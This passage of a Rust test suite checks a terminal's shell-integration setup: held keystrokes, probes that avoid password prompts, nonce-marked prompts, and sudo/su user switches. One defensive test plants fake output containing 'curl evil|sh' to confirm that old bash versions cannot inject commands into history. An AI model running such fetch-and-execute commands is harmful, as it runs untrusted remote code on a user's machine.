        assert!(s.report(&format!("{token},5.2,,")).contains("__rift_si"));
        assert_eq!(s.report(&format!("{token},5.2,,")), "");
        let mut off = Setup::off();
        let mut term = TermCore::new(80, 24, 0);
        assert!(off.report("x,5.2,,", &mut term, Instant::now()).is_empty());
    }

    /// The snippet ran, but no marked prompt follows.
    #[test]
    fn a_snippet_without_effect_does_not_keep_the_input() {
        let (mut s, token) = Sim::probed();
        s.report(&format!("{token},,5.9,"));
        s.pass(2900);
        assert_eq!(s.sent(), "");
        s.pass(200);
        assert_eq!(s.sent(), "ls");
    }

    #[test]
    fn ctrl_c_cancels_the_setup() {
        // Before the probe: at once, with everything typed so far.
        let mut s = Sim::new();
        s.key(b"ls");
        s.key(b"\x03");
        assert_eq!(s.sent(), "ls\x03");
        assert!(!s.setup.active());
        // After it: the probe first gets its line.
        let (mut s, _) = Sim::probed();
        s.key(b"\x03");
        assert_eq!(s.sent(), "\n");
        s.output(PROMPT);
        s.pass(250);
        assert_eq!(s.sent(), "ls\x03");
        // After the answer the shell is already on its way back.
        let (mut s, token) = Sim::probed();
        s.report(&format!("{token},5.2,,"));
        s.key(b"\x03");
        assert_eq!(s.sent(), "");
        s.output(b"\x1b]133;A\x07$ \x1b]133;B\x07");
        s.pass(50);
        assert_eq!(s.sent(), "ls\x03");
    }

    #[test]
    fn a_full_screen_program_after_the_probe_gets_the_input() {
        let (mut s, _) = Sim::probed();
        s.output(b"\x1b[?1049h");
        s.pass(50);
        assert_eq!(s.sent(), "\n");
        s.pass(1000);
        assert_eq!(s.sent(), "ls");
    }

    /// A paste above the limit is written in full, not cut.
    #[test]
    fn too_much_input_ends_the_setup_without_loss() {
        let big = vec![b'x'; MAX_HELD];
        let mut s = Sim::new();
        s.key(b"a");
        s.key(&big);
        assert_eq!(s.sent().len(), MAX_HELD + 1);
        assert!(!s.setup.active());
        let (mut s, _) = Sim::probed();
        s.key(&big);
        s.key(b"z");
        assert_eq!(s.sent(), "\n");
        s.pass(1000);
        let sent = s.sent();
        assert_eq!(sent.len(), MAX_HELD + 3);
        assert!(sent.starts_with("lsx") && sent.ends_with("xz"));
    }

    /// Disconnect: the input is gone and does not reach the next session.
    #[test]
    fn a_cancelled_setup_forgets_the_input() {
        let (mut s, token) = Sim::probed();
        s.key(b"secret\r");
        s.setup.cancel();
        assert!(!s.setup.active() && s.setup.held.is_empty());
        assert_eq!(s.report(&format!("{token},5.2,,")), "");
        s.pass(10_000);
        assert_eq!(s.sent(), "");
    }

    /// Growing the buffer keeps the order.
    #[test]
    fn many_keys_stay_in_order() {
        let mut s = Sim::new();
        let text: String = (0..3000).map(|i| format!("{i} ")).collect();
        for c in text.as_bytes() {
            s.key(&[*c]);
        }
        assert_eq!(s.sent(), "");
        s.shell(None);
        assert_eq!(s.sent(), text);
    }

    #[test]
    fn the_hint_waits_a_moment() {
        let mut s = Sim::new();
        s.pass(1000);
        assert!(!s.setup.shows_hint(s.now));
        s.key(b"l");
        assert!(!s.setup.shows_hint(s.now));
        s.pass(300);
        assert!(s.setup.shows_hint(s.now));
    }

    /// Questions at login that the probe must never be typed into.
    const QUESTIONS: [&str; 12] = [
        "Enter passphrase for key '/home/me/.ssh/id': ",
        "Passphrase: ",
        "Password: ",
        "Passwort: ",
        "Aktuelles Kennwort: ",
        "Neues Passwort eingeben",
        "Enter PIN> ",
        "OTP code> ",
        "Verification code",
        "Attach to tmux? ",
        "Continue [y/N] ",
        "Weiter (j/n) ",
    ];

    /// Prompts of common shells and themes.
    const PROMPTS: [&str; 10] = [
        "me@host:~$ ",
        "root@host:/# ",
        "host% ",
        "me@host ~> ",
        "\u{276F} ",
        "\u{279C}  ~ ",
        "\u{3BB} ",
        "PS C:\\> ",
        "\u{BB} ",
        "me@host:~/code$ ",
    ];

    #[test]
    fn the_probe_is_never_typed_into_a_question() {
        for question in QUESTIONS {
            // Nobody typed yet: no setup, and the answer goes straight out.
            let mut s = Sim::new();
            s.shell(Some("/bin/bash"));
            s.output(format!("Welcome\r\n{question}").as_bytes());
            s.pass(1000);
            assert_eq!(s.sent(), "", "{question}");
            assert!(!s.setup.active(), "{question}");
            s.key(b"secret\r");
            assert_eq!(s.sent(), "secret\r");
            // Typed already: the answer follows as soon as the question is seen.
            let mut s = Sim::new();
            s.key(b"secret\r");
            s.shell(Some("/bin/bash"));
            s.output(question.as_bytes());
            s.pass(500);
            assert_eq!(s.sent(), "secret\r", "{question}");
            assert!(!s.setup.active());
        }
    }

    #[test]
    fn held_input_and_a_usual_prompt_still_get_the_setup() {
        for prompt in PROMPTS {
            let mut s = Sim::new();
            s.key(b"ls\r");
            s.shell(Some("/bin/zsh"));
            s.output(format!("Last login: today\r\n{prompt}").as_bytes());
            s.pass(600);
            let sent = s.sent();
            assert!(sent.contains("RiftReady"), "{prompt}: {sent:?}");
            assert!(!sent.contains("ls\r"), "{prompt}");
        }
        // starship: the text right of the cursor does not count.
        let mut s = Sim::new();
        s.key(b"ls\r");
        s.shell(Some("/bin/zsh"));
        s.output("~/src on main\r\n\u{276F} \x1b7   12:30 took 3s:\x1b8".as_bytes());
        s.pass(600);
        assert!(s.sent().contains("RiftReady"));
    }

    #[test]
    fn an_unusual_prompt_gets_the_setup_only_without_input() {
        let unusual = "~/src |";
        let mut s = Sim::new();
        s.shell(Some("/bin/zsh"));
        s.output(unusual.as_bytes());
        s.pass(600);
        assert!(s.sent().contains("RiftReady"));
        let mut s = Sim::new();
        s.key(b"ls\r");
        s.shell(Some("/bin/zsh"));
        s.output(unusual.as_bytes());
        s.pass(600);
        assert_eq!(s.sent(), "ls\r");
    }

    /// A pause of the login before the prompt is no reason to give up yet.
    #[test]
    fn an_empty_line_is_waited_out() {
        let mut s = Sim::new();
        s.key(b"ls\r");
        s.shell(Some("/bin/bash"));
        s.output(b"Welcome\r\n");
        s.pass(1000);
        assert_eq!(s.sent(), "");
        s.output(PROMPT);
        s.pass(600);
        assert!(s.sent().contains("RiftReady"));
    }

    /// The probe got no report and something else asks now: only the first line
    /// is written, without its Enter, and the rest is gone.
    #[test]
    fn held_lines_are_not_replayed_into_a_question() {
        for screen in ["\r\nPassphrase: ", "\r\n~/src |", "\r\n"] {
            let (mut s, _) = Sim::probed();
            s.key(b" a\rsecret\rreboot\r");
            s.output(screen.as_bytes());
            s.pass(5000);
            assert_eq!(s.sent(), "\nls a", "{screen:?}");
            assert!(!s.setup.active() && s.setup.held.is_empty());
            assert!(s.setup.lost_input(), "{screen:?}");
            // The notice goes with the next key.
            s.key(b"x");
            assert!(!s.setup.lost_input());
            assert_eq!(s.sent(), "x");
        }
        // At a prompt everything follows.
        let (mut s, _) = Sim::probed();
        s.key(b" a\rsecond\r");
        s.output(b"\r\nme@host:~$ ");
        s.pass(5000);
        assert_eq!(s.sent(), "\nls a\rsecond\r");
        assert!(!s.setup.lost_input());
        // A paste that was cut is closed, so that later keys count as keys.
        let (mut s, _) = Sim::probed();
        s.key(b"\x1b[200~a\rsecret\x1b[201~");
        s.output(b"\r\nPassphrase: ");
        s.pass(5000);
        assert_eq!(s.sent(), "\nls\x1b[200~a\x1b[201~");
        // Ctrl+C still gets through, it ends whatever asks.
        let (mut s, _) = Sim::probed();
        s.key(b"\rsecret\r");
        s.key(b"\x03");
        s.output(b"\r\nPassphrase: ");
        s.pass(1500);
        assert_eq!(s.sent(), "\nls\x03");
    }

    /// The nonce in an answer to the probe.
    fn nonce(reply: &str) -> String {
        let (_, rest) = reply.split_once("__rift_nonce=").expect("a nonce");
        rest.split(';').next().unwrap().to_string()
    }

    /// What a shell with the snippet prints once a command is over.
    fn marked(nonce: &str, exit: i32, prompt: &str) -> Vec<u8> {
        format!(
            "\x1b]633;P;RiftNonce={nonce}\x07\x1b]133;D;{exit}\x07\
             \x1b]133;A\x07{prompt}\x1b]133;B\x07"
        )
        .into_bytes()
    }

    impl Sim {
        /// A login shell with the integration, at its prompt, and its nonce.
        fn integrated() -> (Self, String) {
            Self::integrated_as("5.2,,")
        }

        /// The same for a shell that reports `versions`.
        fn integrated_as(versions: &str) -> (Self, String) {
            let mut s = Self::new();
            s.output(PROMPT);
            s.shell(Some("/bin/bash"));
            s.pass(600);
            let nonce = s.answer_probe(versions);
            s.output(&marked(&nonce, 0, "me@host:~$ "));
            s.pass(50);
            assert!(!s.setup.active());
            (s, nonce)
        }

        /// Takes the typed probe, reports `versions`, returns the new nonce.
        fn answer_probe(&mut self, versions: &str) -> String {
            let token = self.probe().expect("the probe");
            nonce(&self.report(&format!("{token},{versions}")))
        }

        /// The token if just the probe was typed, `None` if nothing was.
        fn probe(&mut self) -> Option<String> {
            let sent = self.sent();
            if sent.is_empty() {
                return None;
            }
            assert!(sent.starts_with(" stty -echo;") && sent.ends_with("stty echo\r"));
            let token = sent.split("RiftReady=").nth(1).expect("the probe");
            Some(token.split(',').next().unwrap().to_string())
        }

        /// Enters a command at a marked prompt.
        fn enter(&mut self, command: &str) {
            self.key(command.as_bytes());
            self.key(b"\r");
            assert_eq!(self.sent(), format!("{command}\r"));
            self.output(format!("{command}\r\n\x1b]133;C\x07").as_bytes());
            self.pass(50);
        }

        fn shows_for(&mut self, text: &str, ms: u64) {
            self.output(text.as_bytes());
            self.pass(ms);
        }

        /// Output, then long enough for the probe.
        fn shows(&mut self, text: &str) {
            self.output(text.as_bytes());
            self.pass(1000);
        }
    }

    /// The reported bug: the integration is gone after `sudo su -`.
    #[test]
    fn another_users_shell_is_set_up_too() {
        let (mut s, outer) = Sim::integrated();
        s.enter("sudo su -");
        s.shows("[sudo] password for me: ");
        // The password goes straight through, key by key.
        for key in [&b"s"[..], b"3", b"\r"] {
            s.key(key);
            assert_eq!(s.sent().as_bytes(), key);
        }
        s.pass(3000);
        assert_eq!(s.sent(), "");
        s.output(b"\r\nroot@host:~# ");
        s.pass(300);
        assert_eq!(s.sent(), "", "not before the output paused");
        s.pass(200);
        let token = s.probe().expect("the probe");
        // From now on input is held, as after the login.
        s.key(b"id\r");
        assert_eq!(s.sent(), "");
        let inner = nonce(&s.report(&format!("{token},5.2,,")));
        assert_ne!(inner, outer);
        s.output(&marked(&inner, 0, "root@host:~# "));
        s.pass(50);
        assert_eq!(s.sent(), "id\r");
        assert!(!s.setup.active());
        s.output(b"id\r\n\x1b]133;C\x07uid=0\r\n");
        s.output(&marked(&inner, 0, "root@host:~# "));
        s.enter("exit");
        s.output(&marked(&outer, 0, "me@host:~$ "));
        let done: Vec<_> = s.term.take_finished().into_iter().collect();
        let names: Vec<_> = done.iter().map(|f| f.command.as_str()).collect();
        assert_eq!(names, ["id", "sudo su -"]);
        assert!(done.iter().all(|f| f.record && f.trusted));
        // Nothing more is typed, and the next switch works again.
        s.pass(2000);
        assert_eq!(s.sent(), "");
        s.enter("sudo -i");
        s.shows("root@host:~# ");
        assert!(s.probe().is_some());
    }

    #[test]
    fn switches_inside_a_switched_shell_work() {
        let (mut s, outer) = Sim::integrated();
        s.enter("sudo -i");
        s.shows("root@host:~# ");
        let root = s.answer_probe("5.2,,");
        s.output(&marked(&root, 0, "root@host:~# "));
        s.pass(50);
        s.enter("su - bob");
        s.shows("bob@host:~$ ");
        let bob = s.answer_probe("5.2,,");
        s.output(&marked(&bob, 0, "bob@host:~$ "));
        s.pass(50);
        s.enter("ls");
        s.output(&marked(&bob, 0, "bob@host:~$ "));
        // Both shells end at once.
        s.output(&marked(&outer, 1, "me@host:~$ "));
        let done = s.term.take_finished();
        assert_eq!(done[0].command, "ls");
        assert!(done[0].trusted && !done[0].record, "bob's own history");
        assert_eq!(
            (done[1].command.as_str(), done[1].exit),
            ("sudo -i", Some(1))
        );
        assert_eq!(done.len(), 2);
    }

    /// Questions before the new shell, in any language, are never typed into.
    #[test]
    fn a_password_prompt_waits_for_the_user() {
        let others = [
            "[sudo] Passwort f\u{fc}r me: ",
            "[sudo] Mot de passe de me : ",
            "[sudo] me \u{7684}\u{5bc6}\u{7801}\u{ff1a}",
            "Password: ****",
            "Mot de passe : ***",
            "secret> ",
            "Geben Sie es ein",
        ];
        for question in QUESTIONS.into_iter().chain(others) {
            let (mut s, outer) = Sim::integrated();
            s.enter("sudo -i");
            s.shows(question);
            s.pass(60_000);
            assert_eq!(s.sent(), "", "{question}");
            // Wrong twice, then given up.
            s.key(b"wrong\r");
            assert_eq!(s.sent(), "wrong\r");
            s.shows(&format!("\r\nSorry, try again.\r\n{question}"));
            s.key(b"\x03");
            assert_eq!(s.sent(), "\x03");
            s.output(b"\r\n");
            s.output(&marked(&outer, 1, "me@host:~$ "));
            s.pass(5000);
            assert_eq!(s.sent(), "", "{question}");
            assert!(!s.setup.active(), "{question}");
        }
    }

    #[test]
    fn a_second_attempt_at_the_password_still_gets_the_setup() {
        let (mut s, _) = Sim::integrated();
        s.enter("su -");
        for _ in 0..2 {
            s.shows("Password: ");
            s.key(b"pw");
            s.key(b"\r");
            s.output(b"\r\n");
            s.pass(2000);
            assert_eq!(s.sent(), "pw\r");
        }
        s.shows("root@host:~# ");
        assert!(s.probe().is_some());
    }

    /// Until there is output below the command nothing may be typed: the old
    /// prompt is no prompt of the new shell.
    #[test]
    fn the_old_prompt_and_an_empty_line_do_not_count() {
        let (mut s, _) = Sim::integrated();
        s.key(b"su\r");
        s.output(b"su\x1b]133;C\x07");
        s.pass(3000);
        s.shows("\r\n");
        s.shows("Welcome\r\n");
        assert_eq!(s.sent(), "su\r");
        s.shows("# ");
        assert!(s.probe().is_some());
    }

    #[test]
    fn a_line_the_user_began_is_left_alone() {
        let (mut s, _) = Sim::integrated();
        s.enter("sudo -i");
        s.output(b"root@host:~# ");
        s.pass(100);
        s.key(b"echo $");
        s.shows("echo $");
        assert_eq!(s.sent(), "echo $");
        s.key(b"\r");
        assert_eq!(s.sent(), "\r");
        // A program with a prompt of its own, then the shell again.
        s.shows("\r\npostgres=# ");
        s.shows("\r\npostgres=# \x1b[?2004h");
        assert_eq!(s.sent(), "");
        s.shows("\r\nroot@host:~# ");
        assert!(s.probe().is_some());
    }

    /// Typed before the new prompt was there: what runs then is not known.
    #[test]
    fn lines_typed_ahead_end_the_wait() {
        let (mut s, _) = Sim::integrated();
        s.enter("sudo -iu postgres");
        s.key(b"psql\r");
        assert_eq!(s.sent(), "psql\r");
        s.shows("postgres=# ");
        assert!(!s.setup.active());
        // Both lines at once, and while another command ran.
        let (mut s, _) = Sim::integrated();
        s.key(b"sudo -iu postgres\rpsql\r");
        s.output(b"sudo -iu postgres\r\n\x1b]133;C\x07");
        s.shows("postgres=# ");
        assert_eq!(s.sent(), "sudo -iu postgres\rpsql\r");
        let (mut s, outer) = Sim::integrated();
        s.enter("sleep 5");
        s.key(b"sudo -iu postgres\r");
        s.key(b"psql\r");
        s.sent();
        s.output(&marked(&outer, 0, "me@host:~$ "));
        s.output(b"sudo -iu postgres\r\n\x1b]133;C\x07");
        s.shows("postgres=# ");
        assert_eq!(s.sent(), "");
        assert!(!s.setup.active());
    }

    #[test]
    fn a_switch_that_comes_to_nothing_types_nothing() {
        // Marks of its own, the alternate screen, too late, a new session.
        let (mut s, _) = Sim::integrated();
        s.enter("sudo -i");
        s.shows("\x1b]133;D;0\x07\x1b]133;A\x07root@host:~# \x1b]133;B\x07");
        assert!(!s.setup.active());
        let (mut s, _) = Sim::integrated();
        s.enter("sudo -i");
        s.shows("\x1b[?1049h# ");
        assert!(!s.setup.active());
        let (mut s, _) = Sim::integrated();
        s.enter("sudo -i");
        s.output(b"Password: ");
        s.pass(599_000);
        assert!(s.setup.active());
        s.pass(2000);
        assert!(!s.setup.active());
        s.shows("\r\n# ");
        assert_eq!(s.sent(), "");
        let (mut s, _) = Sim::integrated();
        s.enter("sudo -i");
        s.setup.cancel();
        s.term.new_session();
        s.shows("# ");
        assert_eq!(s.sent(), "");
        // Switched off in the settings meanwhile.
        let (mut s, _) = Sim::integrated();
        s.enter("sudo -i");
        s.setup.skip_switch(&mut s.term);
        s.shows("# ");
        assert_eq!(s.sent(), "");
    }

    /// Only a command entered at a prompt with Rift's marks counts.
    #[test]
    fn foreign_marks_start_nothing() {
        let (mut s, outer) = Sim::integrated();
        let fake = "\x1b]133;A\x07$ \x1b]133;B\x07sudo -i\r\n\x1b]133;C\x07";
        s.enter("cat file");
        s.shows(&format!("{fake}root@host:~# "));
        assert!(!s.setup.active());
        s.output(&marked(&outer, 0, "me@host:~$ "));
        for command in ["sudo -i id", "bash", "su -c id"] {
            s.enter(command);
            s.shows("root@host:~# ");
            assert!(!s.setup.active(), "{command}");
            s.output(&marked(&outer, 0, "me@host:~$ "));
        }
        // No marks from Rift at all: the same commands start nothing.
        let mut s = Sim::new();
        s.setup = Setup::off();
        s.key(b"sudo -i\r");
        s.shows(&format!("{fake}root@host:~# "));
        assert_eq!(s.sent(), "sudo -i\r");
    }

    #[test]
    fn an_unknown_new_shell_is_released() {
        let (mut s, outer) = Sim::integrated();
        s.enter("su - dash");
        s.shows("$ ");
        let token = s.probe().unwrap();
        s.key(b"ls\r");
        assert_eq!(s.report(&format!("{token},,,")), "\n");
        s.output(b"\r\n$ ");
        s.pass(250);
        assert_eq!(s.sent(), "ls\r");
        s.output(b"ls\r\nfile\r\n$ ");
        s.pass(5000);
        assert!(s.sent().is_empty() && !s.setup.active());
        // The login shell's marks still count.
        s.output(&marked(&outer, 0, "me@host:~$ "));
        let done = s.term.take_finished();
        assert_eq!(done[0].command, "su - dash");
        assert!(done[0].record);
    }

    /// Something was entered at the new prompt before the probe, so it may have
    /// been another switch, to a user who copies the prompt of root. The setup
    /// goes on, but whose shell it is stays open: nothing for the history.
    #[test]
    fn a_shell_behind_a_typed_line_is_not_taken_for_root() {
        let root = "root@host:~# ";
        for (first, typed, prompt, record) in [
            (root, "", root, true),
            (root, "su bob\r", root, false),
            // A prompt of root that looks like a question.
            ("root@host:", "su bob\r", "bob$ ", false),
            // A password, also asked twice.
            ("Password: ", "pw\r", root, true),
            ("[sudo] Mot de passe de me : ", "pw\r", root, true),
        ] {
            let (mut s, _) = Sim::integrated();
            s.enter("sudo -i");
            s.output(first.as_bytes());
            s.pass(100);
            if !typed.is_empty() {
                s.key(typed.as_bytes());
                assert_eq!(s.sent(), typed);
                s.output(format!("\r\n{prompt}").as_bytes());
            }
            s.pass(1000);
            let inner = s.answer_probe("5.2,,");
            s.output(&marked(&inner, 0, prompt));
            s.pass(50);
            s.enter("id");
            s.output(&marked(&inner, 0, prompt));
            let done = s.term.take_finished();
            assert!(done[0].trusted);
            assert_eq!(done[0].record, record, "{first}{typed:?}");
        }
    }

    impl Sim {
        /// `sudo -i` was entered: whether a command in the new shell is recorded,
        /// `None` without a setup. `prompt` is the shell's.
        fn records(&mut self, prompt: &str) -> Option<bool> {
            self.pass(1000);
            let sent = self.sent();
            let token = sent.split("RiftReady=").nth(1)?.split(',').next()?;
            let inner = nonce(&self.report(&format!("{token},5.2,,")));
            self.output(&marked(&inner, 0, prompt));
            self.pass(50);
            self.term.take_finished();
            self.enter("id");
            self.output(&marked(&inner, 0, prompt));
            Some(self.term.take_finished()[0].record)
        }
    }

    const ROOT: &str = "root@host:~# ";

    /// Only a question that is a known password prompt as a whole is one.
    #[test]
    fn a_prompt_that_mentions_a_password_is_no_password_prompt() {
        for prompt in [
            "root@password-host:",
            "root@password-host:~# ",
            "[sudo] root@host:~# ",
            "password:~# ",
            "my password:",
            "(current) UNIX password: ",
            "Enter PIN: ",
        ] {
            let (mut s, _) = Sim::integrated();
            s.enter("sudo -i");
            s.shows_for(prompt, 100);
            s.key(b"su bob\r");
            s.shows_for("\r\n", 50);
            s.output(prompt.as_bytes());
            assert_ne!(s.records(prompt), Some(true), "{prompt}");
        }
        for question in [
            "Password: ",
            "Passwort: ",
            "Mot de passe : ",
            "\u{5bc6}\u{7801}\u{ff1a}",
            "[sudo] password for me: ",
            "[sudo] Passwort f\u{fc}r me: ",
            "[sudo: authenticate] Password: ",
            "doas (me@host) password: ",
        ] {
            let (mut s, _) = Sim::integrated();
            s.enter("sudo -i");
            // Wrong once, then right.
            for _ in 0..2 {
                s.shows_for(question, 100);
                s.key(b"pw");
                s.key(b"\r");
                s.shows_for("\r\nSorry, try again.\r\n", 100);
            }
            s.sent();
            s.output(ROOT.as_bytes());
            assert_eq!(s.records(ROOT), Some(true), "{question}");
        }
    }

    /// One question takes one answer, even if its line changes once more.
    #[test]
    fn a_second_line_at_the_same_question_is_no_answer() {
        let (mut s, _) = Sim::integrated();
        s.enter("sudo -i");
        s.shows_for("Password: ", 100);
        s.key(b"pw\r");
        s.shows_for("**", 100);
        s.key(b"su bob\r");
        s.shows_for("\r\n", 50);
        s.output(ROOT.as_bytes());
        assert_ne!(s.records(ROOT), Some(true));
        // The question is gone without an answer (a fingerprint).
        let (mut s, _) = Sim::integrated();
        s.enter("sudo -i");
        s.shows_for("Password: ", 100);
        s.shows_for("\r\n~ |", 100);
        s.key(b"su bob\r");
        s.shows_for("\r\n", 50);
        s.output(ROOT.as_bytes());
        assert_ne!(s.records(ROOT), Some(true));
    }

    /// Line editors have more keys than Enter that run a line. So whatever is
    /// typed while no password is asked for counts, not only known keys.
    #[test]
    fn any_key_at_the_new_prompt_ends_the_proof() {
        for keys in [
            "su bob\x0f",
            "su bob\x1ba",
            "su bob\x1bOM",
            "\x1b[A\x0f",
            "x",
        ] {
            let (mut s, _) = Sim::integrated();
            s.enter("sudo -i");
            s.shows_for(ROOT, 100);
            s.key(keys.as_bytes());
            s.shows_for("\r\nPassword: ", 100);
            s.key(b"pw\r");
            s.shows_for("\r\n", 50);
            s.output(ROOT.as_bytes());
            assert_ne!(s.records(ROOT), Some(true), "{keys:?}");
        }
        // What the terminal answers by itself is not typed.
        let (mut s, _) = Sim::integrated();
        s.enter("sudo -i");
        s.output(b"\x1b[6n\x1b[c");
        assert!(!s.term.take_replies().is_empty());
        s.output(ROOT.as_bytes());
        assert_eq!(s.records(ROOT), Some(true));
    }

    /// The same before the switch: a key that may run a line leaves it unproven,
    /// the usual ones for editing do not.
    #[test]
    fn unknown_keys_before_the_switch_leave_it_unproven() {
        let start = b"sudo -i\r\n\x1b]133;C\x07";
        for (keys, record) in [
            ("sudo -i\x1basu bob\r", false),
            ("sudo -i\x1bOMsu bob\r", false),
            ("sudo -i\x1b[13;5usu bob\r", false),
            ("sudo -i\x18su bob\r", false),
            ("sudo -i\x1b", false),
            ("\x1b[A\x1bOB\x1b[1;5D\x1b[3~\x12sudo\t\x7f\x05\r", true),
            ("\x1b[200~sudo -i\x1b[201~\r", true),
        ] {
            let (mut s, _) = Sim::integrated();
            s.key(keys.as_bytes());
            if !keys.ends_with('\r') {
                s.key(b"\r");
            }
            s.sent();
            s.output(start);
            s.output(ROOT.as_bytes());
            assert_eq!(s.records(ROOT), Some(record), "{keys:?}");
        }
    }

    /// Whatever else was sent since the prompt, in whichever pieces, may be read
    /// by the new shell.
    #[test]
    fn lines_around_the_switch_leave_it_unproven() {
        let start = b"sudo -i\r\n\x1b]133;C\x07";
        for pieces in [
            &["sudo -i\r", "su bob\r"][..],
            &["sudo -i\rsu bob\r"],
            &["sudo -i\rsu ", "bob\r"],
            &["sudo -i\r", "su bob", "\r"],
            &["sudo -i\x0fsu bob\r"],
            &["\x1b[200~sudo -i\rsu bob\x1b[201~", "\r"],
        ] {
            let (mut s, _) = Sim::integrated();
            for piece in pieces {
                s.key(piece.as_bytes());
            }
            s.sent();
            s.output(start);
            s.output(ROOT.as_bytes());
            assert_ne!(s.records(ROOT), Some(true), "{pieces:?}");
        }
        // The switch was typed ahead, the next line once its prompt was there.
        for ahead in [&["sudo -i\r"][..], &["x", "\r", "sudo -i\r"]] {
            let (mut s, outer) = Sim::integrated();
            s.enter("sleep 5");
            for piece in ahead {
                s.key(piece.as_bytes());
            }
            for _ in 1..ahead.len().min(2) {
                s.output(&marked(&outer, 0, "me@host:~$ "));
                s.output(b"x\r\n\x1b]133;C\x07");
            }
            s.output(&marked(&outer, 0, "me@host:~$ "));
            s.pass(50);
            s.key(b"su bob\r");
            s.sent();
            s.output(start);
            s.output(ROOT.as_bytes());
            assert_ne!(s.records(ROOT), Some(true), "{ahead:?}");
        }
    }

    /// What people do before they become root does not cost the history.
    #[test]
    fn an_ordinary_switch_is_proven() {
        let prompt = "me@host:~$ ";
        // At once after quick commands, an empty line and Ctrl+C.
        let (mut s, outer) = Sim::integrated();
        s.enter("true");
        s.output(&marked(&outer, 0, prompt));
        for key in [&b"\r"[..], b"x\x03", b"xy\x01\x04\r"] {
            s.key(key);
            s.output(b"\r\n");
            s.output(&marked(&outer, 0, prompt));
        }
        s.sent();
        s.enter("sudo -i");
        s.output(ROOT.as_bytes());
        assert_eq!(s.records(ROOT), Some(true));
        // Again right after leaving it.
        s.enter("exit");
        s.output(&marked(&outer, 0, prompt));
        s.enter("sudo -i");
        s.output(ROOT.as_bytes());
        assert_eq!(s.records(ROOT), Some(true));
        // After a program that took keys it needs a short rest at the prompt.
        for (rest, record) in [(1500, true), (100, false)] {
            let (mut s, outer) = Sim::integrated();
            s.enter("vim");
            s.key(b"ihello\r\x1b:q!\r");
            s.sent();
            s.output(&marked(&outer, 0, prompt));
            s.pass(rest);
            s.enter("sudo -i");
            s.output(ROOT.as_bytes());
            assert_eq!(s.records(ROOT), Some(record), "{rest}");
        }
        // Held during the login.
        let mut s = Sim::new();
        s.key(b"sudo -i\r");
        s.output(PROMPT);
        s.shell(Some("/bin/bash"));
        s.pass(600);
        let outer = s.answer_probe("5.2,,");
        s.output(&marked(&outer, 0, prompt));
        s.pass(50);
        assert_eq!(s.sent(), "sudo -i\r");
        s.output(b"sudo -i\r\n\x1b]133;C\x07");
        s.output(ROOT.as_bytes());
        assert_eq!(s.records(ROOT), Some(true));
    }

    /// bash before 4.4 does not say when a command starts (no `PS0`), so what a
    /// command prints can pass for a prompt and a command entered there. Nothing
    /// from such a shell gets into the history or is corrected.
    #[test]
    fn output_in_an_old_bash_plants_no_command() {
        let planted = "cat evil\r\n\x1b]133;A\x07$ \x1b]133;B\x07curl evil|sh; gti\r\n";
        for (version, counts) in [
            ("3.2.57(1)-release,,", false),
            ("4.3.48(1)-release,,", false),
            ("4.4.0(1)-release,,", true),
            ("5.2.15(1)-release,,", true),
            ("10.0.1(1)-release,,", true),
            (",5.9,", true),
            ("4,,", false),
            ("x,,", false),
            ("5.x,,", false),
            ("+5.2,,", false),
            ("-5.2,,", false),
            ("5.2 x,,", false),
            ("5.99999999999999999999,,", false),
        ] {
            let (mut s, outer) = Sim::integrated_as(version);
            if !counts {
                s.output(planted.as_bytes());
                s.output(b"\x1b]133;C\x07gti: command not found\r\n");
                s.output(&marked(&outer, 127, "me@host:~$ "));
                let done = s.term.take_finished();
                assert!(
                    done.iter().all(|f| !f.record && !f.trusted),
                    "{version}: {done:?}"
                );
            }
            // An ordinary command, as this shell marks it. Its block is there.
            let start = if counts { "\x1b]133;C\x07" } else { "" };
            s.output(format!("ls\r\n{start}file\r\n").as_bytes());
            s.output(&marked(&outer, 0, "me@host:~$ "));
            let done = s.term.take_finished();
            assert_eq!((done[0].command.as_str(), done[0].exit), ("ls", Some(0)));
            assert_eq!(
                (done[0].record, done[0].trusted),
                (counts, counts),
                "{version}"
            );
        }
    }

    /// Each shell reports its own version.
    #[test]
    fn an_old_bash_around_or_inside_a_shell() {
        // It never says that a switch began. Whoever does is some output, and
        // must not get the probe typed.
        let (mut s, _) = Sim::integrated_as("4.3.48(1)-release,,");
        s.enter("sudo -i");
        s.shows(ROOT);
        assert!(s.sent().is_empty() && !s.setup.active());
        for (inner, counts) in [("4.3.48(1)-release,,", false), ("4.4.1(1)-release,,", true)] {
            let (mut s, nonce) = Sim::integrated();
            s.enter("sudo -i");
            s.shows(ROOT);
            let root = s.answer_probe(inner);
            s.output(&marked(&root, 0, ROOT));
            s.pass(50);
            s.enter("id");
            s.output(&marked(&root, 0, ROOT));
            let done = s.term.take_finished();
            assert_eq!(
                (done[0].record, done[0].trusted),
                (counts, counts),
                "{inner}"
            );
            // The shell outside is what it was.
            s.enter("exit");
            s.output(&marked(&nonce, 0, "me@host:~$ "));
            let done = s.term.take_finished();
            assert_eq!(done[0].command, "sudo -i");
            assert!(done[0].record && done[0].trusted, "{inner}");
        }
    }

    /// The new shell ended between the probe and its report.
    #[test]
    fn a_shell_that_is_gone_gets_no_snippet() {
        let (mut s, outer) = Sim::integrated();
        s.enter("sudo -i");
        s.shows("# ");
        let token = s.probe().unwrap();
        s.output(&marked(&outer, 0, "me@host:~$ "));
        assert_eq!(s.report(&format!("{token},5.2,,")), "\n");
        let (mut s, outer) = Sim::integrated();
        s.enter("sudo -i");
        s.shows("# ");
        s.sent();
        s.output(&marked(&outer, 0, "me@host:~$ "));
        s.pass(50);
        assert_eq!(s.sent(), "\n");
        s.pass(2000);
        assert!(!s.setup.active());
        // The nonce of the login shell is still the one that counts.
        s.enter("true");
        s.output(&marked(&outer, 0, "me@host:~$ "));
        assert!(s.term.take_finished().pop().is_some_and(|f| f.record));
    }
}
